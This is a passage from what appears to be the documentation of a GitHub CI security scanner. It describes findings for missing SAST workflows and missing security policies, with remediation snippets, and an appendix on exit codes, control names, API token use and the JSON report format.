version: 2
updates:
  - package-ecosystem: github-actions
    directory: /
    schedule: { interval: weekly }
    cooldown: { default-days: 3, semver-major-days: 7 }
  - package-ecosystem: npm            # or pip / gomod / cargo / …
    directory: /
    schedule: { interval: weekly }
```

Alternative: a minimal `renovate.json` at the repo root:

```json
{
  "$schema": "https://docs.renovatebot.com/renovate-schema.json",
  "extends": ["config:recommended"],
  "pinDigests": true
}
```

Either one satisfies the rule.

---

## ISSUE-904 — `sast-workflow-missing`

**Severity:** `low` • **Control:** `repositoriesMustRunSAST`

None of the repository's workflows invokes a recognised SAST
scanner (CodeQL, Semgrep, SonarQube, Trivy config scan, Snyk,
FOSSA, Bearer, DevSkim, gitleaks, …). Static analysis catches
whole vulnerability classes — injection, unsafe deserialisation,
crypto misuse — before they reach production; leaving it out of
CI means the only gate is manual review, which misses regressions
exactly when the diff is large.

Drop a CodeQL workflow (free for public repos) under
`.github/workflows/codeql.yml`:

```yaml
name: CodeQL
on:
  push: { branches: [main] }
  pull_request: { branches: [main] }

permissions:
  contents: read
  security-events: write

jobs:
  analyze:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: github/codeql-action/init@v3
        with: { languages: go }     # or javascript / python / …
      - uses: github/codeql-action/analyze@v3
```

Semgrep, SonarCloud, Trivy config-scan, Snyk, Bearer all qualify.
The list is kept broad so the rule does not force a specific
vendor.

---

## ISSUE-905 — `security-policy-missing`

**Severity:** `low` • **Control:** `repositoriesMustPublishSecurityPolicy`

The repository has no `SECURITY.md` (nor `.github/SECURITY.md`,
nor `docs/SECURITY.md`) documenting the vulnerability disclosure
process. Researchers who find an issue have no public contact
beyond opening a GitHub issue — which defeats coordinated
disclosure and trains them to dump vulnerabilities in the open.

A two-paragraph `SECURITY.md` at the root is enough:

```markdown
# Security Policy

## Supported versions

The latest minor release and the previous one receive security
patches. Older releases do not.

## Reporting a vulnerability

Send a private report via GitHub's **Security → Report a
vulnerability** flow, or email security@example.com. We
acknowledge within 48 hours and aim for a fix (or a coordinated
disclosure plan) within 14 days.
```

GitHub picks up any of the three canonical locations and links
the policy from the repo landing page and the "Security" tab.

---

## Appendix

### Exit codes

| Code | Meaning |
| :--- | :--- |
| `0` | The Plumber Score meets the gate (`--min-points` / `--min-score`) |
| `1` | The Plumber Score is below the gate |
| `2` | Invalid usage, configuration, or a runtime / provider / auth / network failure |
| `3` | A check could not be verified and `--fail-warnings` is set (e.g. an action version that could not be resolved), or the run was degraded, and a blocking platform gate (exit 1) outranks it |

### `.plumber.yaml` control names

Each rule's `ControlName` (used with `--controls` / `--skip-controls`
and in `.plumber.yaml`) is declared in
[`control/codes.go`](../control/codes.go). A few shortcuts:

| Code | ControlName |
| :--- | :--- |
| ISSUE-102 / 103 | `containerImageMustNotUseForbiddenTags` |
| ISSUE-701 | `actionsMustBePinnedByCommitSha` |
| ISSUE-713 | `githubActionMustComeFromAuthorizedSources` _(`minimumStars` requires the GitHub API)_ |
| ISSUE-705 | `untrustedTriggersMustNotWriteCache` |
| ISSUE-706 | `dockerfilesMustPinBaseImageByDigest` |
| ISSUE-712 | `releaseWorkflowsMustSignArtefacts` |
| ISSUE-402 | `externalRefsMustNotCollide` |
| ISSUE-703 | `actionsMustNotCarryKnownCVEs` |
| ISSUE-711 | `actionsMustNotDuplicateRunnerBuiltins` |
| ISSUE-714 / 715 / 716 | `actionsMustNotExecuteMutableRemoteCode` |
| ISSUE-718 | `workflowLockfileMustListReferences` |
| ISSUE-213 | `workflowMustNotExportEntireGitHubContext` |
| ISSUE-214 | `workflowMustPinPackageInstalls` |
| ISSUE-215 | `workflowMustNotInjectVarsInScripts` |
| ISSUE-308 | `workflowMustNotIndexSecretsDynamically` |
| ISSUE-309 | `workflowMustNotExportEntireSecretsContext` |
| ISSUE-802 / 415 | `workflowMustNotUseDangerousTriggers`, `pullRequestTargetMustNotCheckoutHead` |
| ISSUE-902 | `dependabotEcosystemsMustHaveCooldown` |
| ISSUE-903 | `repositoriesMustConfigureDependencyUpdates` |
| ISSUE-904 | `repositoriesMustRunSAST` |
| ISSUE-905 | `repositoriesMustPublishSecurityPolicy` |

### API-backed rules

ISSUE-702 / 703 / 707 / 708 / 709 / 711 / 713 and the ISSUE-714/715/716
family call the GitHub API **in process** via `github.com/cli/go-gh`,
which reuses the locally stored `gh` token. The action metadata (archived
flag, stars, releases, tags, refs, advisories) is read through the GraphQL
API, many actions per query; on GitHub Enterprise Server the advisories
and the immutable-release flag are read over REST. On github.com, one
GraphQL query also reads the scanned repository: its default branch,
visibility and full name, the branches `branchMustBeProtected` names with
their protected flag, and the authors of its latest releases. The branch
listing, protection details, rulesets, environments and Actions runs stay
on REST, and so does every read of the scanned repository on GitHub
Enterprise Server. In remote mode (`--project` without a checkout), one
GraphQL query reads the workflow listing and every workflow file, on
github.com and GitHub Enterprise Server alike, and one more reads the local
composite actions the workflows call. A file GitHub does not return in full
is read over REST.
Plumber never shells out to the `gh` binary (or any other external
binary) during analysis — see getplumber/plumber#310. A GitHub analyze
needs a token: without one, it stops at startup and says how to set one
up, since GraphQL has no anonymous access.

Token resolution order: `GH_TOKEN` → `GITHUB_TOKEN` →
`GH_ENTERPRISE_TOKEN` → the `gh` CLI's per-host token.

If the action lives in an org behind an IP allow list (which blocks the
runner's `GITHUB_TOKEN`), set `PLUMBER_METADATA_TOKEN` to a token with
public-repository read so version resolution still works. Without it
Plumber skips the check and says so, rather than guessing. GraphQL has no
anonymous access, so there is no anonymous fallback.

To analyze a local clone without the GitHub API (sealed CI environments,
offline runs), switch it off explicitly. The API-backed rules then stay
silent (no false positives). Remote mode (`--project` without a checkout)
reads the workflows through the API, so it always needs a token.

```bash
export PLUMBER_DISABLE_GITHUB_API=1
```

### JSON output schema

```bash
plumber analyze --print=false --output findings.json
```

```json
{
  "projectPath": "owner/repo",
  "ciValid": true,
  "cliVersion": "0.7.18",
  "configFileSha256": "9f2c4b1e7a6d3f80c5e2b7d4a19f6c3e8b0d5a7f2c4e6b8d1a3f5c7e9b2d4f6a",
  "ci": {
    "runId": "123456789",
    "runAttempt": "1",
    "runUrl": "https://github.com/owner/repo/actions/runs/123456789/attempts/1"
  },
  "findings": [
    {
      "code": "ISSUE-802",
      "severity": "critical",
      "message": "job \"preview\" is reachable via the dangerous trigger \"pull_request_target\"",
      "job": "pr-preview/preview",
      "file": ".github/workflows/pr-preview.yml",
      "line": 13
    }
  ]
}
```

`cliVersion`, `configFileSha256` and `ci` are the provenance keys the hosted score service's verifier reads to check a push against the certificate the provider's OIDC token attests (see [Signed push](https://getplumber.io/docs/plumber-score/signed-push)):

- `cliVersion`: the binary that produced the report.
- `configFileSha256`: the sha256 of the raw, committed `.plumber.yaml` bytes the run loaded. Empty when the run used the embedded default config, never the hash of that default, so the service never mistakes a default run for a file.
- `ci`: the GitHub Actions run that produced the report (`runId`, `runAttempt`, `runUrl`). Present only on GitHub Actions; omitted everywhere else, including GitLab CI and local runs.
